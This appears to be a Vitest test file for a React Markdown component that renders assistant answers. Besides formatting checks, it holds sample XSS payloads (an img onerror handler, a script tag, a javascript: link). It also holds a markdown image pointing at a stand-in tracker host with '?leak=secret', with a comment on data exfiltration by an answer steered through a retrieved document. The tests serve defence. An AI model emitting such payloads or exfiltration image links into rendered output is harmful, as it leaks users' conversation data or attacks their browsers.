/**
 * Tests for Markdown: assistant answers rendered as formatted HTML.
 *
 * Besides "does **bold** become <strong>?", the last two tests are security checks: text from an
 * answer must never be able to inject HTML (scripts, images) or `javascript:` links.
 */
import { describe, expect, it } from "vitest";
import { render, screen } from "@testing-library/react";
import { Markdown } from "./Markdown";

describe("Markdown", () => {
  it("renders bold text, lists and inline code as real elements", () => {
    render(<Markdown text={"Some **bold** text\n\n- one\n- two\n\nUse `yarn dev`"} />);

    expect(screen.getByText("bold").tagName).toBe("STRONG");
    expect(screen.getAllByRole("listitem").map((item) => item.textContent)).toEqual(["one", "two"]);
    expect(screen.getByText("yarn dev").tagName).toBe("CODE");
  });

  it("applies our styling without leaking react-markdown's internal `node` prop into the HTML", () => {
    const { container } = render(<Markdown text={"A paragraph\n\n> a quote"} />);

    expect(screen.getByText("A paragraph")).toHaveClass("mb-4");
    expect(container.querySelector("[node]")).toBeNull();
  });

  it("renders fenced code blocks inside <pre>", () => {
    const { container } = render(<Markdown text={"```ts\nconst x = 1;\n```"} />);

    expect(container.querySelector("pre code")).toHaveTextContent("const x = 1;");
  });

  it("renders GitHub-style tables (remark-gfm)", () => {
    render(<Markdown text={"| Name | Score |\n| --- | --- |\n| doc.pdf | 0.92 |"} />);

    expect(screen.getByRole("table")).toBeInTheDocument();
    expect(screen.getByRole("cell", { name: "doc.pdf" })).toBeInTheDocument();
  });

  it("opens links in a new tab, safely", () => {
    render(<Markdown text="See [the docs](https://example.com)" />);

    const link = screen.getByRole("link", { name: "the docs" });
    expect(link).toHaveAttribute("href", "https://example.com");
    expect(link).toHaveAttribute("target", "_blank");
    expect(link).toHaveAttribute("rel", "noopener noreferrer");
  });

  it("never renders raw HTML from the text (no injected scripts or images)", () => {
    const { container } = render(
      <Markdown text={'Hi <img src="x" onerror="alert(1)"> <script>alert(2)</script>'} />,
    );

    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("script")).toBeNull();
  });

  it("never loads images from an answer; shows them as a link the user can choose to open", () => {
    // An answer (e.g. steered by a retrieved document) could hide conversation data in an image URL.
    // A rendered <img> would send it to that server immediately, without any click.
    const { container } = render(
      <Markdown text="![chart](https://tracker.example/pixel.png?leak=secret)" />,
    );

    expect(container.querySelector("img")).toBeNull();
    const link = screen.getByRole("link", { name: "Image: chart" });
    expect(link).toHaveAttribute("href", "https://tracker.example/pixel.png?leak=secret");
    expect(link).toHaveAttribute("rel", "noopener noreferrer");
  });

  it("shows an image inside a link as plain text, so there is never a link inside a link", () => {
    // `[![badge](img-url)](page-url)`: the outer link is kept; the image becomes its text.
    // A link inside a link is invalid HTML (React reports it as an error).
    const { container } = render(
      <Markdown text="[![build status](https://ci.example/badge.svg)](https://ci.example/build)" />,
    );

    expect(container.querySelector("a a")).toBeNull();
    expect(container.querySelector("img")).toBeNull();
    const link = screen.getByRole("link", { name: "Image: build status" });
    expect(link).toHaveAttribute("href", "https://ci.example/build");
  });

  it("removes dangerous javascript: links", () => {
    render(<Markdown text="[click me](javascript:alert(1))" />);

    // The text stays, but the link points nowhere dangerous.
    const link = screen.getByText("click me").closest("a");
    expect(link?.getAttribute("href") ?? "").not.toContain("javascript:");
  });
});
